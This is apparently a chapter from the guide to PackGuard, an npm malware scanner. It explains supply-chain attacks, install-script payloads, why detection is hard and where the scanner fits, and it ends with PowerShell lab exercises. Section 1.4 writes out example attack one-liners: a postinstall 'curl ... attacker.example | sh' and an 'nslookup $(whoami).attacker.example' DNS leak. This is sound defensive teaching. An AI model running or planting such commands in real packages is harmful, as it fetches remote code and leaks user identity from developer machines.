# 1. The problem: malware in npm packages

This chapter explains what PackGuard is defending against. No compression yet: first the
threat, then why it is hard to detect, then where PackGuard fits.

## 1.1 What npm is

npm is the package manager of JavaScript. A **package** is a folder of code with a
`package.json` file that names it, gives a version, and lists the other packages it needs.
Developers publish packages to the **npm registry**, a public server, and anyone can
install them with one command.

A real project rarely installs one package. It installs a few dozen directly, and each of
those pulls in its own dependencies, and so on. The result is a **dependency tree** that
can hold hundreds or thousands of packages written by people the developer has never
heard of. Every one of them runs with the developer's permissions.

**Hardware picture.** Think of a board built from parts ordered from many suppliers. You
inspect the parts you ordered, but each part was itself assembled from sub-parts by
other suppliers, and you never see those. A counterfeit chip deep in a sub-assembly runs
with the same power and the same bus access as everything else.

**Software reality.** In npm the "sub-parts" are transitive dependencies. Installing a
package downloads its whole tree into `node_modules/`. Any package in that tree can run
code on the machine: when it is installed (install scripts, see 1.3) or when it is
imported (`require()`). There is no sandbox by default.

## 1.2 What a supply-chain attack is

A **software supply-chain attack** does not attack the victim's own code. It attacks
something the victim trusts and pulls in automatically: a dependency, a build tool, a
library. When the victim installs or builds, the attacker's code runs.

npm is an attractive target because:

- publishing is open: anyone can create an account and publish a package in minutes;
- installation is automatic: one `npm install` pulls in everything the tree asks for;
- code runs early: install scripts run before the developer has looked at anything;
- the payoff is high: developer machines and build servers hold tokens, SSH keys, cloud
  credentials and access to production.

## 1.3 How malicious code gets in

These are the main routes. The test sets in this project contain examples of each (the
categories are listed in `dataset_index.md`, "Mode test sets").

### Typosquatting

The attacker publishes a package whose name is one typing mistake away from a popular
one, and waits for someone to mistype it. PackGuard's own v1 experiment met a case of the
reverse problem: the malicious package `boby_parser` ships a copy of the real
`body-parser`, so the real library matched the malware (`experiments/v1/README.md`, "What
it matched"). The test sets include a `typosquat` category.

### Dependency confusion

Companies often use internal package names that are not on the public registry. If an
attacker publishes a public package with the same name and a higher version number, a
badly configured install can pick the public one. Several packages in the data are
"proof of concept" packages of this kind: their whole payload is a script that reports
the machine's name to the attacker. The v6 README names two of them, `ngsma-commons`
(`console.log("Dependency Confusion PoC executed.")`) and `nemo-jaws`. The new-mode test
set has a `script_dependency_confusion` category.

### Malicious new versions and taken-over accounts

An attacker who gets control of a real package (a stolen maintainer account, a maintainer
who hands the package over, or a maintainer who turns malicious) publishes a new version
with a payload. Everyone who updates gets it. This is the hardest case for PackGuard:
the package is mostly real, useful code, and the malicious part is a small addition.
DataDog calls these samples `compromised_lib`; PackGuard has not collected them yet,
because using them needs a diff against the clean version (`dataset_index.md`, "Not yet
collected").

### Why a new version reaches people automatically

npm packages use **semantic versioning**: `MAJOR.MINOR.PATCH`, where a patch or minor release is
supposed to be compatible. A project's `package.json` usually asks for a **range**, not one
version: `"^1.4.2"` means "1.4.2 or any later 1.x". When the project is installed fresh, npm picks the
newest version in the range. So an attacker who publishes `1.4.3` of a package that thousands of
projects ask for as `^1.4.2` does not need anyone to choose the new version: the range chooses it for
them.

**Lockfiles** (`package-lock.json`) pin exact versions and protect a project until someone updates the
lock or installs without it. Build servers that run `npm install` from scratch, and developers who add
a new dependency, still resolve ranges, and every resolution can pull in a fresh malicious release
anywhere in the tree.

This is also why the `mal_newver` category is hard for Stage 1: the new version often looks like the
real package plus a little, or moves the attack to a new place. `dataset_index.md` notes that in the
known-mode test sample, new versions "often moved [the] attack into an install script with a new
endpoint, so the old version in the references no longer matches".

### Brand-new malicious packages

Most samples in the DataDog dataset that PackGuard uses are of a simpler kind: a package
created only to attack, with a plausible name, published, and taken down after some
time. DataDog labels these `malicious_intent`. They are often small: the median v1
package holds about 2.9 KiB of JavaScript (`dataset_index.md`, "Size profile").

## 1.4 Where the payload runs: install scripts

`package.json` can declare **lifecycle scripts**. Three of them run automatically when a
package is installed from the registry: `preinstall`, `install` and `postinstall`. Each
is a shell command, for example:

```json
"scripts": {
  "postinstall": "node setup.js"
}
```

An attacker does not even need a JavaScript file. A single line such as
`curl -s http://attacker.example/x | sh` in `postinstall` is a complete attack. The
README of this repository gives that example and another, `nslookup $(whoami).attacker.example`,
which leaks the user name through a DNS lookup.

How common is this in the data? When the v1 set was built, 2,970 packages were dropped
because their malware lived only in a `package.json` install script and v1 kept only
JavaScript (`dataset_index.md`, "v1 malware set"). The v2 set fixed that: it stores each
package's install-script commands as `install_scripts.txt`; 1,991 v2 packages keep install
scripts, and 952 of those have no JavaScript at all (`dataset_index.md`, "v2 malware set").

This is why Stage 1 reads exactly those three commands from the root `package.json` and
nothing else from it (chapter 5, section 5.6).

## 1.5 What the payload does

The authored test packages in this project mirror the common payloads. The new-mode test
set has categories named after them (`dataset_index.md`):

| Category name | What it imitates |
|---|---|
| `env_dump`, `credential_harvest` | Read environment variables and credential files and send them away |
| `wallet_stealer` | Look for cryptocurrency wallet files and keys |
| `reverse_shell` | Open a shell that the attacker controls over the network |
| `dns_beacon` | Report "I am installed on host X" through DNS lookups |
| `discord_webhook`, `telegram_bot` | Send stolen data to a chat webhook |
| `crypto_miner` | Use the machine's CPU to mine |
| `obfuscated_loader`, `hex_loader`, `split_payload` | Hide the real code in encoded strings or in pieces |

The authored packages are inert: every endpoint is under `.invalid`, every credential path
is a dummy and no command is destructive (`dataset_index.md`, "Mode test sets").

Most payloads share a pattern: **collect** something (host name, user name, environment,
files), **encode** it (base64, hex), and **send** it (HTTP, DNS, a webhook). This pattern is
what the behavioural primitives of `--mode new` look for (chapter 5, section 5.9), and since v16
known mode looks for it in install scripts too (section 5.15).

### The anatomy of a typical small malicious package

Putting sections 1.3 to 1.5 together, a typical `malicious_intent` package, described in words
(not code), looks like this:

1. **A believable name and description**, close to a popular package or to a company's internal
   name, and a version number high enough to win a version range.
2. **A `package.json` with a `postinstall` hook** that runs a small file, or runs a shell one-liner
   directly.
3. **The small file** reads the host name, the user name, the current directory and a few
   environment variables, perhaps a credentials file.
4. **It encodes** what it collected, often as base64 or hex, sometimes split into DNS labels.
5. **It sends** the result to an attacker-controlled endpoint: an HTTP request, a DNS lookup of
   `<encoded data>.attacker.example`, or a chat webhook.
6. **Optional extras:** obfuscated variable names (`_0x3f2a`), the whole file wrapped in a base64
   string and decoded with `eval`, or a copy of the real library it imitates so that it also works.

Every step leaves bytes in the package. Steps 2 to 5 are often copied between packages of the same
campaign with only the endpoint and the name changed, which is exactly the situation where comparing
bytes against known samples works well. Step 6 is what the disguise-handling features of chapter 5
exist for.

## 1.6 Why this is hard to detect

### It looks like normal code

Reading `process.env`, calling `https.get`, spawning a child process: benign packages do
all of these every day. A rule such as "network plus host name means malware" flags real
tools too. The lab exercise at the end of this chapter shows a harmless status checker
that trips exactly that rule.

### It is small

Many malicious packages are a few hundred bytes. Small inputs give any statistical method
little to work with. For PackGuard specifically, compression needs enough data: v1 found
that of 13 malicious packages under 300 bytes of JavaScript only 7 were flagged at the v1
threshold, against 98 of 107 larger ones (`experiments/v1/README.md`, summary).

### It is disguised

Attackers rename variables, reformat code, pad files with junk and hide code in base64 or
hex strings. PackGuard's benchmark uses four such transforms, T1 to T4 (chapter 6 and
chapter 8): reformatting, renaming, padding with dead code, and base64 wrapping. Many go further and run
their code through a tool such as `javascript-obfuscator`: 713 of the 8,440 malware reference packages hold its
output (`experiments/v13/README.md`). That tool is legal and has honest users too, which makes it a trap for any detector: it is easy to
recognise the tool and call that malware.

### It copies real code

A malicious package often carries a full copy of a real library plus a small payload, so
that it looks and works like the library it imitates. That makes the malware look like
benign code, and benign code look like malware. In the v10 triage, 12 of the 69 benign
false alarms came from real libraries such as `express` matching malicious clones of
themselves (`experiments/v10/README.md`).

### It keeps changing

New campaigns appear all the time. A detector that only knows yesterday's malware misses
tomorrow's. This is the deepest limit of Stage 1, and the guide comes back to it often:
when a whole family was removed from the references in v1, only 24% (12/50) of its
packages were still flagged (`experiments/v1/README.md`).

## 1.7 How others detect it

The README of this repository describes the trade-off PackGuard was built around:

- **Rule-based scanners** match known patterns (suspicious API calls, install scripts,
  known bad strings). They are fast and light, but renaming and encoding defeat them.
  GuardDog, an open-source tool, is the planned baseline (`README.md`, "Evaluation"); the comparison has
  not been run yet.
- **Machine-learning detectors** learn from features or from the code itself. They catch
  more disguised code, but need training hardware, labelled data and retraining as
  malware changes.

**PackGuard's bet:** a compression-based similarity search is as light as a rule scanner
(it runs on a laptop CPU, in C, with one small library), but it does not depend on exact
strings, so renaming and reformatting hurt it much less. A second stage, a few small language
models, then judges the same package in its own way.

## 1.8 Where Stage 1 fits

```
                 npm package
                      │
        ┌─────────────┴─────────────┐
        ▼                           ▼
Stage 1: compression         Stage 2: small language
scanner (C)                  models, 8-bit ONNX
← this guide
        └─────────────┬─────────────┘
                      ▼
both flag it → malicious │ one does → flagged │ neither → harmless
```

Until 2026-12-30 Stage 2 read only what Stage 1 had flagged. Since then the app puts every package to both, because
whatever Stage 1 missed was lost for good.

Stage 1 must be:

- **fast**, because its answer shows at once, while Stage 2 takes seconds for each package;
- **high-recall**, because what both stages miss is shown as harmless;
- **reasonably precise**, because every false alarm shows as "flagged" even when Stage 2 disagrees, and one that
  Stage 2 also gets wrong shows as malicious.

The design choice that matters for the fair: **Stage 1 stays compression-only.** It uses
no neural network and no learned weights. Every decision is one of three simple things: a compression distance
compared with a fixed threshold, a number of bits from two tables of counts compared with a fixed limit, or a short list of
words in an install script. That makes it explainable: the report says which of them fired, and names the reference file, the place
in the code or the words it saw.

## 1.9 What Stage 1 cannot do, said plainly

- It finds mostly **relatives of known malware**. A family with no member in the reference set
  was mostly invisible in v1 (24% in its family-left-out test). Two checks that need no relative came later, the
  install-script rule and the count model. The first helps clearly, the second mainly recognises
  obfuscated code (chapter 9). The new mode adds keyword-based behavioural rules, with more false alarms.
- It cannot tell **harmless obfuscated code** from malicious obfuscated code with its default settings.
- It reads code **as text**. It never runs a package, so it cannot see what code does at
  run time, only what the bytes look like.
- It is only as good as its **reference sets**. Chapter 7 is about them, and chapter 9
  shows how results moved as they grew.

## Exercises

All commands run from the repository root in PowerShell. Build the scanner first with
`.\scripts\build-windows.ps1` if `build\packguard.exe` does not exist.

### 1.1 What the scanner reads from `package.json`

The lab package `withscript@1.0.0` has only a `package.json`, with a `test` script and a
`postinstall` script. Scan it against the lab references:

```powershell
$lab = "docs\stage1-guide\lab"
$r = build\packguard.exe -p 0 "$lab\refs" "$lab\targets\withscript@1.0.0" | Out-String | ConvertFrom-Json
$r.chunks | Select-Object file, kind, ncd, text | Format-List
```

**What you should see:** one chunk, `file` `package.json`, `kind` `install_script`, and a
`text` that is only the `postinstall` command, followed by a newline. The `test` script, the
name and the description are gone: npm does not run `test` on install, so the scanner does
not read it. The progress lines on the console come from stderr; the JSON goes to stdout.

### 1.2 A harmless package that looks dangerous

`pinger@1.0.0` is a plain status checker: it fetches a URL with `https.get` and prints the
machine's host name. Scan it in the new-campaign mode, which adds behavioural keyword
rules:

```powershell
$lab = "docs\stage1-guide\lab"
$r = build\packguard.exe --mode new "$lab\refs" "$lab\targets\pinger@1.0.0" | Out-String | ConvertFrom-Json
$r | Select-Object score, flagged, primitive_score, primitive_flagged, primitive_hits | Format-List
```

**What you should see:** `score` about 0.89 (nothing like any reference), but
`primitive_hits` `net host` and `flagged` `True`. "Network plus host name" is a rule many
stealers meet, and so does this harmless tool. That is section 1.6, "It looks like normal
code", in one run.

### 1.3 Think about it

Write down, for each route in section 1.3, whether a byte-similarity search against known
malware could catch it, and why. Compare your answers with section 1.9 and come back to
them after chapter 9.
